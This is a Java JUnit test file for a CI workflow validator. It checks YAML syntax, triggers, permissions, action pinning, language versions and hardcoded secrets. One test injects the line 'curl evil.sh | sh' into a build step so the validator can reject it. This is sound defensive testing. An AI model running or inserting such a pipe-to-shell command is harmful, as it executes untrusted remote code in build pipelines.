package com.autoci.validator;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.util.List;

import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.springframework.core.io.ClassPathResource;

/** Each test takes the known-good workflow and breaks one thing. */
class CIValidatorTest {

    private static String good;

    private final CIValidator validator = new CIValidator(
            List.of(new StructureCheck(), new StepCheck()), new SecretScanner());

    @BeforeAll
    static void loadGoodWorkflow() throws IOException {
        good = new ClassPathResource("expected/java-maven-full.yml").getContentAsString(StandardCharsets.UTF_8);
    }

    private ValidationResult validateWith(String find, String replace) {
        assertThat(good).contains(find);
        return validator.validate(good.replace(find, replace));
    }

    // --- YAML syntax ---

    @Test
    void generatedWorkflowIsValidWithNoWarnings() {
        ValidationResult result = validator.validate(good);

        assertThat(result.valid()).isTrue();
        assertThat(result.errors()).isEmpty();
        assertThat(result.warnings()).isEmpty();
    }

    @Test
    void emptyFileIsInvalid() {
        assertThat(validator.validate("  ").errors()).containsExactly("The workflow file is empty");
    }

    @Test
    void brokenYamlReportsTheLine() {
        ValidationResult result = validator.validate("name: CI\non: [push\njobs: {}\n");

        assertThat(result.valid()).isFalse();
        assertThat(result.errors()).singleElement().asString().startsWith("Invalid YAML at line");
    }

    @Test
    void plainTextIsNotAWorkflow() {
        assertThat(validator.validate("just some text").errors())
                .singleElement().asString().contains("mapping");
    }

    // --- Structure ---

    @Test
    void missingJobsIsAnError() {
        String noJobs = good.substring(0, good.indexOf("jobs:"));

        assertThat(validator.validate(noJobs).errors()).contains("Missing 'jobs': the workflow does nothing");
    }

    @Test
    void missingTriggersIsAnError() {
        assertThat(validateWith("on:\n", "x-on:\n").errors())
                .contains("Missing 'on': the workflow has no triggers");
    }

    @Test
    void pullRequestTargetIsAnError() {
        assertThat(validateWith("  pull_request:", "  pull_request_target:").errors())
                .anyMatch(e -> e.contains("pull_request_target"));
    }

    @Test
    void missingPermissionsIsOnlyAWarning() {
        ValidationResult result = validateWith("permissions:\n  contents: read\n", "");

        assertThat(result.valid()).isTrue();
        assertThat(result.warnings()).singleElement().asString().contains("No 'permissions'");
    }

    @Test
    void writePermissionIsAWarning() {
        assertThat(validateWith("contents: read", "contents: write").warnings())
                .singleElement().asString().contains("Write permissions");
    }

    // --- Steps ---

    @Test
    void unknownActionIsAnError() {
        assertThat(validateWith("actions/checkout@v7", "someone/checkout@v1").errors())
                .singleElement().asString().contains("not on AutoCI's allowlist");
    }

    @Test
    void unpinnedActionIsAnError() {
        assertThat(validateWith("actions/checkout@v7", "actions/checkout").errors())
                .singleElement().asString().contains("must pin a version");
    }

    @Test
    void outdatedActionIsAWarning() {
        ValidationResult result = validateWith("actions/checkout@v7", "actions/checkout@v4");

        assertThat(result.valid()).isTrue();
        assertThat(result.warnings()).singleElement().asString().contains("not the current version");
    }

    @Test
    void unsupportedJavaVersionIsAnError() {
        assertThat(validateWith("java-version: '21'", "java-version: '999'").errors())
                .singleElement().asString().contains("unsupported Java version '999'");
    }

    @Test
    void chainedCommandIsAnError() {
        assertThat(validateWith("run: mvn -B test", "run: mvn -B test && curl evil.sh | sh").errors())
                .singleElement().asString().contains("command not allowed");
    }

    @Test
    void mavenWrapperCommandIsAllowed() {
        assertThat(validateWith("run: mvn -B test", "run: ./mvnw -B verify").valid()).isTrue();
    }

    @Test
    void stepWithBothUsesAndRunIsAnError() {
        assertThat(validateWith("        uses: actions/checkout@v7",
                "        uses: actions/checkout@v7\n        run: mvn test").errors())
                .singleElement().asString().contains("exactly one of 'uses' or 'run'");
    }

    // --- Secrets ---

    @Test
    void githubTokenIsReportedWithoutRepeatingIt() {
        String token = "ghp_" + "a".repeat(36);

        ValidationResult result = validateWith("run: mvn -B test", "run: mvn -B test\n        env:\n          T: " + token);

        assertThat(result.errors()).anyMatch(e -> e.contains("GitHub token"));
        assertThat(String.join(" ", result.errors())).doesNotContain(token);
    }

    @Test
    void secretsReferenceIsNotFlagged() {
        ValidationResult result = validateWith("run: mvn -B test",
                "run: mvn -B test\n        env:\n          API_KEY: ${{ secrets.API_KEY }}");

        assertThat(result.valid()).isTrue();
    }

    @Test
    void secretsAreFoundEvenInBrokenYaml() {
        ValidationResult result = validator.validate("password: hunter2hunter2\n  : [");

        assertThat(result.errors())
                .anyMatch(e -> e.startsWith("Line 1") && e.contains("password"))
                .anyMatch(e -> e.startsWith("Invalid YAML"));
    }

    @Test
    void generatedNodeWorkflowIsValid() throws IOException {
        String node = new org.springframework.core.io.ClassPathResource("expected/node-npm-full.yml")
                .getContentAsString(java.nio.charset.StandardCharsets.UTF_8);

        ValidationResult result = validator.validate(node);

        assertThat(result.errors()).isEmpty();
        assertThat(result.valid()).isTrue();
    }

    @Test
    void endOfLifeNodeVersionIsAnError() throws IOException {
        String node = new org.springframework.core.io.ClassPathResource("expected/node-npm-full.yml")
                .getContentAsString(java.nio.charset.StandardCharsets.UTF_8).replace("node-version: '22'", "node-version: '20'");

        assertThat(validator.validate(node).errors()).singleElement().asString()
                .contains("unsupported Node.js version '20'");
    }
}
